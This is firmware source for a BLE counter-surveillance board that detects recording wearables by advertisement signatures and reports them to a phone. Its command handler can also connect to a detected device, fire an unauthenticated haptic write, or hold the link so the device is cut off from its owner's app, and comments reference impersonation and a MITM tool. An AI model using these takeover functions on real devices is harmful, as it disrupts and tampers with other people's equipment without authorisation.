/*
 * bugged-out-sentry: an "am I being bugged?" BLE detector and reporter (XIAO nRF52840).
 *
 * OBSERVER: scans every advertisement and matches it against a table of known
 *   recording-wearable signatures (128-bit service UUIDs, 16-bit service UUIDs,
 *   and advertised name prefixes). Each hit is recorded (address, name, RSSI,
 *   matched device, first/last seen, count) and logged over USB-CDC.
 *
 * PERIPHERAL: advertises a "Sentry" GATT service so a phone or a Web Bluetooth
 *   page can connect, receive a live notification per detection (compact JSON),
 *   and write a command characteristic to act on a target.
 *
 * CENTRAL: on a BUZZ command, it occupies the named target and fires a single
 *   haptic pulse (Omi-family cab1ab96 characteristic), then releases. Full
 *   generic occupy/mirror/relay lives in bugged-out-mitm; this board is the detector
 *   and the trigger.
 *
 * The signature table below is seeded from firmware/app evidence; it is meant to
 * be regenerated from takeover-poc/sentry/signatures.json as that grows.
 *
 * Authorised defensive research. Buzz is ONE pulse per command (never continuous).
 */
#include <zephyr/kernel.h>
#include <zephyr/device.h>
#include <string.h>
#include <stdio.h>
#include <zephyr/drivers/gpio.h>
#include <zephyr/drivers/uart.h>
#include <zephyr/sys/reboot.h>
#include <zephyr/sys/byteorder.h>
#include <zephyr/bluetooth/bluetooth.h>
#include <zephyr/bluetooth/conn.h>
#include <zephyr/bluetooth/uuid.h>
#include <zephyr/bluetooth/gatt.h>
#include <zephyr/logging/log.h>
#include <hal/nrf_power.h>

LOG_MODULE_REGISTER(bugged_out_sentry, LOG_LEVEL_INF);

/* ===================================================================== */
/* Signature table: what a recording wearable looks like on the air.      */
/* ===================================================================== */
enum sig_kind { SIG_UUID128, SIG_UUID16, SIG_MFG, SIG_NAME_PREFIX };
/* MITM scope: open(in) / bonded-or-encrypted(out) / detectable-but-audio-not-on-BLE / unknown */
enum scope { SC_IN, SC_OUT, SC_NOTBLE, SC_UNKNOWN };

struct signature {
	const char *device;        /* human label */
	enum sig_kind kind;
	uint8_t  uuid128[16];      /* little-endian, as it appears on air (SIG_UUID128) */
	uint16_t uuid16;           /* SIG_UUID16 */
	uint16_t mfg_id;           /* SIG_MFG: Bluetooth SIG company id */
	const char *name_prefix;   /* SIG_NAME_PREFIX, case-insensitive */
	enum scope scope;
};

/* The table is GENERATED from sentry/signatures.json by sentry/gen_signatures.py,
 * so the researched catalogue is the single source of truth. Regenerate after
 * editing the JSON; do not hand-edit the rows. */
#include "signatures_gen.h"

static const char *scope_str(enum scope s)
{
	switch (s) {
	case SC_IN:     return "in-scope (open, tappable)";
	case SC_OUT:    return "bonded/encrypted (detect-only)";
	case SC_NOTBLE: return "audio not on BLE (detect-only)";
	default:        return "unknown";
	}
}

/* ===================================================================== */
/* LED                                                                    */
/* ===================================================================== */
static const struct gpio_dt_spec led_r = GPIO_DT_SPEC_GET(DT_ALIAS(led0), gpios);
static const struct gpio_dt_spec led_g = GPIO_DT_SPEC_GET(DT_ALIAS(led1), gpios);
static const struct gpio_dt_spec led_b = GPIO_DT_SPEC_GET(DT_ALIAS(led2), gpios);
static void led_set(bool r, bool g, bool b)
{ gpio_pin_set_dt(&led_r, r); gpio_pin_set_dt(&led_g, g); gpio_pin_set_dt(&led_b, b); }

/* ===================================================================== */
/* Detection table: dedupe + track seen recorders                         */
/* ===================================================================== */
#define MAX_SEEN 32
struct seen_dev {
	bt_addr_le_t addr;
	char  name[24];
	const char *device;     /* matched signature label */
	enum scope scope;
	int8_t rssi;
	uint32_t count;
	int64_t first_ms, last_ms;
	bool used;
};
static struct seen_dev seen[MAX_SEEN];
static int n_seen;
static uint32_t total_hits;

static struct bt_conn *phone_conn;   /* the browser/phone on our Sentry service */
static struct bt_conn *tgt_conn;     /* our occupy link to a detected target */
static bt_addr_le_t tgt_addr;

/* forward */
static void sentry_notify_detection(struct seen_dev *d, bool is_new);

static struct seen_dev *find_seen(const bt_addr_le_t *a)
{
	for (int i = 0; i < n_seen; i++)
		if (seen[i].used && !bt_addr_le_cmp(&seen[i].addr, a)) return &seen[i];
	return NULL;
}

/* ===================================================================== */
/* Advert parsing + matching                                              */
/* ===================================================================== */
struct scan_ctx {
	const struct signature *match;
	char name[24];
	bool have_name;
};

static bool strncasematch(const char *s, const char *prefix)
{
	size_t n = strlen(prefix);
	for (size_t i = 0; i < n; i++) {
		char a = s[i], b = prefix[i];
		if (a >= 'A' && a <= 'Z') a += 32;
		if (b >= 'A' && b <= 'Z') b += 32;
		if (a != b || a == '\0') return false;
	}
	return true;
}

static bool adv_parse(struct bt_data *data, void *user_data)
{
	struct scan_ctx *c = user_data;

	if (data->type == BT_DATA_NAME_COMPLETE || data->type == BT_DATA_NAME_SHORTENED) {
		size_t n = MIN(data->data_len, sizeof(c->name) - 1);
		memcpy(c->name, data->data, n); c->name[n] = '\0'; c->have_name = true;
	} else if (data->type == BT_DATA_UUID128_ALL || data->type == BT_DATA_UUID128_SOME) {
		for (int off = 0; off + 16 <= data->data_len && !c->match; off += 16)
			for (int s = 0; s < N_SIGS; s++)
				if (SIGS[s].kind == SIG_UUID128 &&
				    !memcmp(data->data + off, SIGS[s].uuid128, 16)) { c->match = &SIGS[s]; break; }
	} else if (data->type == BT_DATA_UUID16_ALL || data->type == BT_DATA_UUID16_SOME) {
		for (int off = 0; off + 2 <= data->data_len && !c->match; off += 2) {
			uint16_t v = sys_get_le16(data->data + off);
			for (int s = 0; s < N_SIGS; s++)
				if (SIGS[s].kind == SIG_UUID16 && SIGS[s].uuid16 == v) { c->match = &SIGS[s]; break; }
		}
	} else if (data->type == BT_DATA_MANUFACTURER_DATA && data->data_len >= 2 && !c->match) {
		uint16_t company = sys_get_le16(data->data);   /* first 2 bytes = SIG company id */
		for (int s = 0; s < N_SIGS; s++)
			if (SIGS[s].kind == SIG_MFG && SIGS[s].mfg_id == company) { c->match = &SIGS[s]; break; }
	}
	return true;   /* keep parsing all AD structures */
}

static void record_hit(const bt_addr_le_t *addr, int8_t rssi, struct scan_ctx *c)
{
	total_hits++;
	struct seen_dev *d = find_seen(addr);
	bool is_new = false;
	if (!d) {
		if (n_seen >= MAX_SEEN) return;   /* table full; keep earliest */
		d = &seen[n_seen++];
		memset(d, 0, sizeof(*d));
		bt_addr_le_copy(&d->addr, addr);
		d->first_ms = k_uptime_get();
		d->used = true;
		is_new = true;
	}
	d->rssi = rssi;
	d->count++;
	d->last_ms = k_uptime_get();
	d->device = c->match->device;
	d->scope = c->match->scope;
	if (c->have_name) { strncpy(d->name, c->name, sizeof(d->name) - 1); d->name[sizeof(d->name) - 1] = '\0'; }

	if (is_new || (d->count % 100) == 0) {
		char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(addr, s, sizeof(s));
		LOG_WRN("%s RECORDING DEVICE: %s  addr=%s  name='%s'  rssi=%d  (%s)",
			is_new ? ">>> NEW" : "still here:", d->device, s, d->name, rssi, scope_str(d->scope));
		led_set(true, false, false);   /* red blip */
	}
	sentry_notify_detection(d, is_new);
}

static void scan_cb(const bt_addr_le_t *addr, int8_t rssi, uint8_t adv_type,
		    struct net_buf_simple *ad)
{
	struct scan_ctx c = {0};
	struct net_buf_simple copy = *ad;   /* bt_data_parse consumes the buf */
	bt_data_parse(ad, adv_parse, &c);
	if (!c.match && (adv_type == BT_GAP_ADV_TYPE_SCAN_RSP || !c.have_name)) {
		/* nothing yet; also re-check name-prefix sigs against any name we got */
	}
	if (!c.match && c.have_name) {
		for (int s = 0; s < N_SIGS; s++)
			if (SIGS[s].kind == SIG_NAME_PREFIX && strncasematch(c.name, SIGS[s].name_prefix))
				{ c.match = &SIGS[s]; break; }
	}
	ARG_UNUSED(copy);
	if (c.match) record_hit(addr, rssi, &c);
}

/* ===================================================================== */
/* Sentry GATT service (phone / Web Bluetooth)                            */
/* ===================================================================== */
/* b0dd1e55 = "boddless/bugged"; svc + detections(notify) + command(write) + status(notify). */
#define SENTRY_SVC_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0001,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_DET_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0002,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_CMD_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0003,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
#define SENTRY_STA_VAL  BT_UUID_128_ENCODE(0xb0dd1e55,0x0004,0x4b7a,0x9c3e,0x0f1a2b3c4d5e)
static struct bt_uuid_128 sentry_svc = BT_UUID_INIT_128(SENTRY_SVC_VAL);
static struct bt_uuid_128 sentry_det = BT_UUID_INIT_128(SENTRY_DET_VAL);
static struct bt_uuid_128 sentry_cmd = BT_UUID_INIT_128(SENTRY_CMD_VAL);
static struct bt_uuid_128 sentry_sta = BT_UUID_INIT_128(SENTRY_STA_VAL);
static bool sta_subscribed;
static void sta_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{ sta_subscribed = (value == BT_GATT_CCC_NOTIFY); }
static void sentry_notify_status(void);

static bool det_subscribed;
static void det_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{ det_subscribed = (value == BT_GATT_CCC_NOTIFY); }

/* Browser-driven modes against a detected target. */
enum tgt_action { ACT_NONE, ACT_BUZZ, ACT_HOLD };
static enum tgt_action tgt_act;
static void cmd_target(const bt_addr_le_t *addr, enum tgt_action act);
static void cmd_release(void);

static ssize_t sentry_cmd_write(struct bt_conn *conn, const struct bt_gatt_attr *attr,
				const void *buf, uint16_t len, uint16_t offset, uint8_t flags)
{
	ARG_UNUSED(conn); ARG_UNUSED(attr); ARG_UNUSED(offset); ARG_UNUSED(flags);
	const uint8_t *p = buf;
	if (len < 1) return len;
	/* target commands: [opcode][addr_type(1)][addr(6, little-endian)] */
	if (p[0] == 0x01 && len >= 8) {            /* buzz: occupy, one haptic pulse, release */
		bt_addr_le_t t = {0}; t.type = p[1]; memcpy(t.a.val, &p[2], 6);
		LOG_INF("command: BUZZ target");
		cmd_target(&t, ACT_BUZZ);
	} else if (p[0] == 0x03 && len >= 8) {     /* takeover: occupy and HOLD (off-air to others) */
		bt_addr_le_t t = {0}; t.type = p[1]; memcpy(t.a.val, &p[2], 6);
		LOG_INF("command: TAKEOVER (hold) target");
		cmd_target(&t, ACT_HOLD);
	} else if (p[0] == 0x04) {                 /* release the held target, resume scanning */
		LOG_INF("command: RELEASE target");
		cmd_release();
	} else if (p[0] == 0x02) {
		LOG_INF("command: clear detection table");
		memset(seen, 0, sizeof(seen)); n_seen = 0;
	}
	return len;
}

BT_GATT_SERVICE_DEFINE(sentry_gatt,
	BT_GATT_PRIMARY_SERVICE(&sentry_svc),
	BT_GATT_CHARACTERISTIC(&sentry_det.uuid, BT_GATT_CHRC_NOTIFY, BT_GATT_PERM_NONE,
			       NULL, NULL, NULL),
	BT_GATT_CCC(det_ccc_changed, BT_GATT_PERM_READ | BT_GATT_PERM_WRITE),
	BT_GATT_CHARACTERISTIC(&sentry_cmd.uuid, BT_GATT_CHRC_WRITE | BT_GATT_CHRC_WRITE_WITHOUT_RESP,
			       BT_GATT_PERM_WRITE, NULL, sentry_cmd_write, NULL),
	BT_GATT_CHARACTERISTIC(&sentry_sta.uuid, BT_GATT_CHRC_NOTIFY, BT_GATT_PERM_NONE,
			       NULL, NULL, NULL),
	BT_GATT_CCC(sta_ccc_changed, BT_GATT_PERM_READ | BT_GATT_PERM_WRITE),
);

/* compact JSON per detection; attrs[2] is the detections value attr */
static void sentry_notify_detection(struct seen_dev *d, bool is_new)
{
	if (!phone_conn || !det_subscribed) return;
	char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&d->addr, s, sizeof(s));
	char js[160];
	int n = snprintf(js, sizeof(js),
		"{\"new\":%d,\"dev\":\"%s\",\"addr\":\"%s\",\"name\":\"%s\",\"rssi\":%d,\"scope\":\"%s\",\"n\":%u}",
		is_new ? 1 : 0, d->device, s, d->name, d->rssi, scope_str(d->scope), d->count);
	if (n <= 0) return;
	bt_gatt_notify(phone_conn, &sentry_gatt.attrs[2], js, MIN((size_t)n, sizeof(js)));
}

/* status channel: the board's current mode/target, so the browser can show it.
 * attrs[7] is the status value attr (primary, det+ccc, cmd, status+ccc). */
static void sentry_notify_status(void)
{
	if (!phone_conn || !sta_subscribed) return;
	char s[BT_ADDR_LE_STR_LEN] = "-";
	if (tgt_conn) bt_addr_le_to_str(&tgt_addr, s, sizeof(s));
	const char *mode = !tgt_conn ? "scan" : tgt_act == ACT_BUZZ ? "buzz" : "held";
	char js[120];
	int n = snprintf(js, sizeof(js), "{\"mode\":\"%s\",\"target\":\"%s\"}", mode, s);
	if (n > 0) bt_gatt_notify(phone_conn, &sentry_gatt.attrs[7], js, MIN((size_t)n, sizeof(js)));
}

/* ===================================================================== */
/* Command: occupy a target and fire ONE haptic pulse (Omi cab1ab96)      */
/* ===================================================================== */
#define OMI_HAPTIC_FALLBACK 0x0027   /* value handle if discovery fails */
static const struct bt_uuid_128 haptic_char_uuid =
	BT_UUID_INIT_128(BT_UUID_128_ENCODE(0xcab1ab96,0x2ea5,0x4f4d,0xbb56,0x874b72cfc984));
static uint16_t haptic_handle;
static struct bt_gatt_discover_params hdisc;
static struct bt_gatt_write_params hwrite;
static uint8_t buzz_val = 0x02;   /* ~300ms pulse */

static void buzz_done(struct bt_conn *conn, uint8_t err, struct bt_gatt_write_params *p)
{
	ARG_UNUSED(p);
	LOG_INF("buzz write: err=%u (one pulse)", err);
	/* release the target shortly after; one pulse only */
	if (tgt_conn) bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
}

static void fire_buzz(struct bt_conn *conn, uint16_t handle)
{
	haptic_handle = handle;
	hwrite.func = buzz_done;
	hwrite.handle = handle;
	hwrite.offset = 0;
	hwrite.data = &buzz_val;
	hwrite.length = 1;
	int e = bt_gatt_write(conn, &hwrite);
	if (e) { LOG_WRN("buzz write start failed (%d); fallback handle", e); }
}

static uint8_t hdisc_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			struct bt_gatt_discover_params *params)
{
	if (!attr) {
		if (!haptic_handle) { LOG_WRN("haptic char not found; using fallback"); fire_buzz(conn, OMI_HAPTIC_FALLBACK); }
		return BT_GATT_ITER_STOP;
	}
	const struct bt_gatt_chrc *chrc = attr->user_data;
	fire_buzz(conn, chrc->value_handle);
	return BT_GATT_ITER_STOP;
}

static void cmd_target(const bt_addr_le_t *addr, enum tgt_action act)
{
	if (tgt_conn) { LOG_WRN("already acting on a target; RELEASE first"); return; }
	tgt_act = act;
	bt_addr_le_copy(&tgt_addr, addr);
	haptic_handle = 0;
	bt_le_scan_stop();   /* pause observing while we occupy */
	int e = bt_conn_le_create(addr, BT_CONN_LE_CREATE_CONN, BT_LE_CONN_PARAM_DEFAULT, &tgt_conn);
	if (e) {
		LOG_WRN("occupy connect failed (%d); resume scanning", e);
		tgt_conn = NULL; tgt_act = ACT_NONE;
		bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
	}
}

static void cmd_release(void)
{
	if (tgt_conn) {
		LOG_INF("releasing held target");
		bt_conn_disconnect(tgt_conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
	}
}

/* ===================================================================== */
/* Connection callbacks (phone on our GATT, and our target link)          */
/* ===================================================================== */
static int start_sentry_adv(void);
/* Restarting advertising from inside the disconnected() callback returns -EACCES
 * ("controller cannot resume connectable advertising"); defer it to a workqueue. */
static void adv_restart_work_handler(struct k_work *work);
static K_WORK_DELAYABLE_DEFINE(adv_restart_work, adv_restart_work_handler);

static void connected(struct bt_conn *conn, uint8_t err)
{
	struct bt_conn_info info; bt_conn_get_info(conn, &info);
	if (info.role == BT_CONN_ROLE_CENTRAL) {   /* our occupy link to a target */
		if (err) { LOG_WRN("target connect failed (%u)", err);
			   if (tgt_conn) { bt_conn_unref(tgt_conn); tgt_conn = NULL; }
			   tgt_act = ACT_NONE; sentry_notify_status();
			   bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb); return; }
		if (tgt_act == ACT_BUZZ) {
			LOG_INF("occupied target; discovering haptic to buzz");
			hdisc.uuid = &haptic_char_uuid.uuid;
			hdisc.type = BT_GATT_DISCOVER_CHARACTERISTIC;
			hdisc.start_handle = 0x0001; hdisc.end_handle = 0xffff; hdisc.func = hdisc_cb;
			if (bt_gatt_discover(conn, &hdisc)) fire_buzz(conn, OMI_HAPTIC_FALLBACK);
		} else {   /* ACT_HOLD: takeover, keep the target off-air until RELEASE */
			LOG_WRN("TAKEOVER: holding target (off-air to its own app) until RELEASE");
			led_set(true, false, false);
			sentry_notify_status();
		}
	} else {   /* a phone / browser connected to our Sentry service */
		if (err) return;
		phone_conn = bt_conn_ref(conn);
		LOG_INF("phone/browser connected to Sentry");
		led_set(false, false, true);
	}
}

static void disconnected(struct bt_conn *conn, uint8_t reason)
{
	if (conn == tgt_conn) {
		LOG_INF("released target (%u); resume scanning", reason);
		bt_conn_unref(tgt_conn); tgt_conn = NULL; tgt_act = ACT_NONE;
		led_set(false, phone_conn ? false : true, phone_conn ? true : false);
		bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
		sentry_notify_status();
	} else if (conn == phone_conn) {
		LOG_INF("phone/browser disconnected (%u)", reason);
		bt_conn_unref(phone_conn); phone_conn = NULL;
		det_subscribed = false; sta_subscribed = false;
		/* re-advertise off the callback context (inline returns -EACCES) */
		k_work_schedule(&adv_restart_work, K_MSEC(200));
	}
}
BT_CONN_CB_DEFINE(conn_cbs) = { .connected = connected, .disconnected = disconnected };

/* ===================================================================== */
/* Advertise the Sentry service so a phone/browser can find us            */
/* ===================================================================== */
static const struct bt_data sentry_ad[] = {
	BT_DATA_BYTES(BT_DATA_FLAGS, BT_LE_AD_GENERAL | BT_LE_AD_NO_BREDR),
	BT_DATA(BT_DATA_UUID128_ALL, sentry_svc.val, 16),
};
static const struct bt_data sentry_sd[] = {
	BT_DATA(BT_DATA_NAME_COMPLETE, "bugged-sentry", 13),
};
/* Control advert as its own EXTENDED-ADV SET (legacy PDUs for phone/Web-Bluetooth
 * compatibility). Being a dedicated set means it can run alongside the clone's
 * advert (stage 2, a 2nd set on identity 1), so the control board stays
 * discoverable even while it is impersonating a target. */
static struct bt_le_ext_adv *ctrl_adv;
static int start_sentry_adv(void)
{
	int err;
	if (!ctrl_adv) {
		struct bt_le_adv_param p = BT_LE_ADV_PARAM_INIT(
			BT_LE_ADV_OPT_CONNECTABLE,   /* legacy ADV_IND (no EXT_ADV opt) */
			BT_GAP_ADV_FAST_INT_MIN_2, BT_GAP_ADV_FAST_INT_MAX_2, NULL);
		err = bt_le_ext_adv_create(&p, NULL, &ctrl_adv);
		if (err) { LOG_WRN("ctrl ext-adv create failed (%d)", err); return err; }
		err = bt_le_ext_adv_set_data(ctrl_adv, sentry_ad, ARRAY_SIZE(sentry_ad),
					     sentry_sd, ARRAY_SIZE(sentry_sd));
		if (err) { LOG_WRN("ctrl ext-adv set_data failed (%d)", err); return err; }
	}
	err = bt_le_ext_adv_start(ctrl_adv, BT_LE_EXT_ADV_START_DEFAULT);
	if (err == -EALREADY) return 0;
	if (err) LOG_WRN("ctrl ext-adv start failed (%d); will retry", err);
	else LOG_INF("advertising 'bugged-sentry' (ext-adv set, legacy PDU)");
	return err;
}

/* deferred + self-retrying: the controller may refuse connectable adv for a few
 * hundred ms after a disconnect, so keep trying until it takes. */
static void adv_restart_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (start_sentry_adv() != 0)
		k_work_schedule(&adv_restart_work, K_MSEC(300));
}

/* hands-free reflash: 1200bps touch */
#define ADAFRUIT_UF2_MAGIC 0x57
static void bootloader_touch_thread(void)
{
	const struct device *cdc = DEVICE_DT_GET(DT_CHOSEN(zephyr_console));
	if (!device_is_ready(cdc)) return;
	while (1) {
		uint32_t baud = 0;
		if (uart_line_ctrl_get(cdc, UART_LINE_CTRL_BAUD_RATE, &baud) == 0 && baud == 1200) {
			nrf_power_gpregret_set(NRF_POWER, 0, ADAFRUIT_UF2_MAGIC);
			sys_reboot(SYS_REBOOT_COLD);
		}
		k_sleep(K_MSEC(200));
	}
}
K_THREAD_DEFINE(btldr_tid, 768, bootloader_touch_thread, NULL, NULL, NULL, 7, 0, 0);

int main(void)
{
	gpio_pin_configure_dt(&led_r, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_g, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_b, GPIO_OUTPUT_INACTIVE);

	int err = bt_enable(NULL);
	if (err) { LOG_ERR("bt_enable failed (%d)", err); return 0; }
	LOG_INF("bugged-out-sentry up: %d known recording-device signatures loaded", N_SIGS);

	start_sentry_adv();
	err = bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
	if (err) { LOG_ERR("scan start failed (%d)", err); return 0; }
	LOG_INF("scanning for recording devices ...");
	led_set(false, true, false);   /* green = watching */

	while (1) {
		k_sleep(K_SECONDS(5));
		led_set(false, phone_conn ? false : true, phone_conn ? true : false);
		LOG_INF("sentry: %d distinct recording devices seen, %u adverts matched (phone=%s sub=%d)",
			n_seen, total_hits, phone_conn ? "yes" : "no", det_subscribed);
		for (int i = 0; i < n_seen; i++) {
			char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&seen[i].addr, s, sizeof(s));
			LOG_INF("  - %s  %s  '%s'  rssi=%d  x%u  (%s)",
				seen[i].device, s, seen[i].name, seen[i].rssi, seen[i].count,
				scope_str(seen[i].scope));
		}
	}
	return 0;
}
